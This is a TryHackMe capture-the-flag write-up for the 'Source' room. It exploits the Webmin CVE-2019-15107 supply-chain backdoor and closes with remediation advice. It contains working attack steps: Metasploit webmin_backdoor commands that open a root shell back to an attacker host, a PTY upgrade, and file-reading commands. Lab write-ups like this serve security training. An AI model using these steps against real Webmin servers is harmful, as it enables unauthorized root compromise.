# TryHackMe — Source

**Platform:** TryHackMe
**Difficulty:** Easy
**OS:** Linux
**Skills:** Webmin fingerprinting, supply-chain backdoor exploitation (CVE-2019-15107)

> This writeup redacts flag values, keeping the method visible without handing over the room's answers directly.

## Summary

Source is an easy-rated, single-exploit boot-to-root room built around **Webmin**, a popular web-based Linux system administration panel. Its name and design reference a genuinely notable real-world incident: a malicious actor compromised Webmin's build infrastructure and planted a deliberate backdoor directly in its source code, which went undetected in official releases for over a year before being disclosed as CVE-2019-15107. Exploiting it grants immediate root-level command execution — no separate privilege escalation step is required.

## Enumeration

### Nmap

```
22/tcp    open  ssh
10000/tcp open  http  (Webmin)
```

Visiting port 10000 presented the standard Webmin login page.

### Version Identification

The installed Webmin version was identified as **1.890**, within the range affected by CVE-2019-15107 (all versions ≤ 1.920).

## Initial Access

### CVE-2019-15107 — Webmin `password_change.cgi` Backdoor

Unlike a typical software vulnerability, CVE-2019-15107 originated from a **supply-chain compromise**: an attacker gained access to Webmin's build/release infrastructure and inserted malicious code directly into `password_change.cgi`, which handles expired-password reset flows. The planted code allows the `old` parameter of a password-change request to be used for **unauthenticated OS command injection**, since it's passed into a shell command with no sanitization — a deliberate backdoor rather than an accidental coding mistake, hidden in plain sight within official Webmin release packages for well over a year before discovery.

### Exploitation via Metasploit

A ready-made Metasploit module exists for this vulnerability:

```
msfconsole
search webmin
use exploit/linux/http/webmin_backdoor
set RHOSTS <target-ip>
set LHOST <attacker-ip>
set SSL true
run
```

Running the exploit returned a command shell with **immediate root-level privileges** — since Webmin itself typically runs as root to manage system configuration, the injected command executes with the same privileges, skipping any separate privilege escalation step entirely.

A standard PTY upgrade was applied for a more usable shell:

```bash
python -c "import pty; pty.spawn('/bin/bash')"
```

### Recovering the Flags

```bash
find / -name user.txt 2>/dev/null
cat /home/dark/user.txt
```

```bash
cat /root/root.txt
```

Both flags were retrieved directly, confirming full compromise with no additional privilege escalation needed.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| CVE-2019-15107 (Webmin supply-chain backdoor) | A malicious actor compromised Webmin's build pipeline and planted a deliberate command injection backdoor in official release packages | Patch/upgrade Webmin to 1.930 or later (the fixed version); verify software supply-chain integrity where possible (checksums, signed releases); restrict management interfaces like Webmin to trusted internal networks only, never exposed directly to the internet |
| Management service running with root privileges | Webmin's process itself ran as root, meaning any code execution bug in it is immediately equivalent to full root compromise | Where possible, run administrative web interfaces with the minimum privileges necessary for their actual function, and apply strict network-level access control regardless |

## Tools Used

- `nmap` — port/service scanning
- Web browser — Webmin version fingerprinting
- Metasploit (`exploit/linux/http/webmin_backdoor`) — CVE-2019-15107 exploitation
- `python` (`pty` module) — shell stabilization
